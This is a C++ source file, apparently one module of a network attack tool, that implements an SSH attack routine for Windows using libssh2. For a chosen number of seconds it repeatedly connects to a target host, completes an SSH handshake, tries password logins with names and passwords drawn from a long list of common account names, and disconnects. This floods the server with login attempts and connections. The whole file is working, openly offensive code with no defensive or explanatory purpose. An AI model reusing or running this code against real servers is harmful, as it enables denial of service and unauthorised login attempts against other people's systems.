#include "SSH.h"
#include <libssh2.h>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <iostream>
#include <chrono>
#include <random>

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "libssh2.lib")
const std::vector<std::string> ssh_names = {
"sysadmin", "root", "admin", "server1", "server2", "dbadmin", "backup", "monitor",
"operator", "service", "daemon", "testuser", "guest", "nobody", "maint", "logwatch",
"automation", "bot", "syslog", "firewall", "vpnadmin", "audit", "sandbox", "netadmin",
"system", "cronjob", "dataadmin", "docker", "provision", "deploy", "security", "user001",
"user002", "testbot", "jenkins", "ciuser", "anonym", "devops", "gitlab", "bitbucket",
"svnuser", "replica", "proxy", "gituser", "buildagent", "automationbot", "puppet", "chef",
"ansible", "terraform", "kubernetes", "helm", "container", "cloudadmin", "localadmin",
"remoteuser", "operator01", "operator02", "iotdevice", "networkmon", "influxdb", "grafana",
"prometheus", "backupagent", "zabbix", "agent007", "sensor", "datareader", "ingestor",
"sparkuser", "hadoop", "scheduler", "etluser", "pipeline", "keymanager", "seclog",
"tunneluser", "filebot", "datacollector", "bastion", "shelladmin", "authuser", "scanner",
"monitoring", "syscheck", "patcher", "runner", "syncuser", "replication", "mirrormanager",
"cloner", "loadbalancer", "webuser", "dbsync", "redisadmin", "dbreader", "dynamodb",
"webapp", "mysqluser", "pgsqladmin", "mariadb", "mongouser", "couchbase", "nodeuser",
"executor", "cloudbot", "replicator", "streambot", "rclone", "repoman", "logger",
"collector", "fileadmin", "archiver", "downloader", "uploader", "sysctl", "systemd",
"journald", "fluentd", "envmgr", "accessmgr", "datamgr", "cachemgr", "keyvault", "credential",
"certmgr", "sshuser", "accessuser", "logrotate", "rsync", "cronuser", "eventlogger",
"alertmgr", "incident", "incidentmgr", "helpdesk", "ticketmgr", "resolver", "queueadmin",
"workqueue", "processor", "procuser", "perfmon", "healthcheck", "watchdog", "tracer",
"debugger", "lintuser", "verifier", "modadmin", "patchadmin", "kerneluser", "scheduler1",
"scheduler2", "scheduler3", "scheduler4", "threadpool", "worker", "sessionadmin", "acluser",
"secuser", "secretmgr", "smoketest", "loadtester", "benchmarker", "stressbot", "testbot1",
"testbot2", "testbot3", "tester", "validator", "perfuser", "logadmin", "netstat", "tcpdump",
"packetuser", "socketbot", "portscanner", "nmapuser", "enumuser", "osintuser", "pentest",
"attackbot", "probeuser", "sniffer", "forensicuser", "incidentbot", "responder", "packetmgr",
"tcpuser", "udpuser", "ipuser", "macuser", "pcapuser", "grepprocess", "tracebot", "probescan",
"threatuser", "vulnbot", "reconbot", "inspectuser", "diagnostic", "perfcheck", "logcheck",
"throttler", "trafficuser", "flowadmin", "packetflow", "intrusionbot", "malwareuser", "sandboxadmin",
"quarantine", "logagent", "datastream", "snmpuser", "dnsadmin", "dnsmgr", "certbot", "sysctluser",
"openvpn", "tunnelmgr", "sshagent", "opensshuser", "scpuser", "sftpadm", "nfsuser", "smbuser",
"sharesync", "nfsmount", "iscsicon", "sysmon", "procmon", "psbot", "dmesguser", "kernelmod",
"modloader", "kexecuser", "vmuser", "hypervisor", "k8suser", "poduser", "containerd", "kubeadmin",
"meshadmin", "linkmgr", "ingressuser", "egressuser", "loadbaladmin", "reverseproxy", "haproxy",
"traefik", "sidecar", "servicemon", "hostuser", "virtuser", "vmadmin", "guestadmin", "vmtool",
"snapshot", "backupmgr", "recoverybot", "restorebot", "timekeeper", "timesync", "ntpuser",
"clockuser", "datetime", "timezone", "updater", "autoheal", "fixerbot", "repairbot", "cleanerbot",
"tmpuser", "tmpcleaner", "garbagecollector", "orphanfinder", "autotune", "optimizer", "autoscaler",
"john", "mary", "james", "patricia", "robert", "linda", "michael", "barbara", "william", "elizabeth"
};

SSH::SSH(const std::string& target, int port, int duration) : target(target), port(port), duration(duration) {
}

std::string SSH::get_random_name() {
    std::random_device rd;
    std::mt19937 gen(rd());
    std::uniform_int_distribution<> distr(0, ssh_names.size() - 1);
    return ssh_names[distr(gen)];
}

void SSH::attack() {
    LIBSSH2_SESSION* session;
    LIBSSH2_CHANNEL* channel;

    auto start_time = std::chrono::steady_clock::now();

    while (true) {
        auto current_time = std::chrono::steady_clock::now();
        auto elapsed_time = std::chrono::duration_cast<std::chrono::seconds>(current_time - start_time).count();
        if (elapsed_time >= duration) {
            break;
        }

        SOCKET sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
        if (sock == INVALID_SOCKET) {
            continue;
        }

        struct sockaddr_in server_addr;
        server_addr.sin_family = AF_INET;
        server_addr.sin_port = htons(port);
        inet_pton(AF_INET, target.c_str(), &server_addr.sin_addr);

        if (connect(sock, (struct sockaddr*)&server_addr, sizeof(server_addr)) != 0) {
            closesocket(sock);
            continue;
        }

        session = libssh2_session_init();
        if (!session) {
            closesocket(sock);
            continue;
        }

        if (libssh2_session_handshake(session, sock)) {
            libssh2_session_free(session);
            closesocket(sock);
            continue;
        }
        std::string username = get_random_name();
        std::string password = get_random_name();
        int auth = libssh2_userauth_password(session, username.c_str(), password.c_str());
        libssh2_session_disconnect(session, "Bye");
        libssh2_session_free(session);

        closesocket(sock);
    }
    libssh2_exit();
}
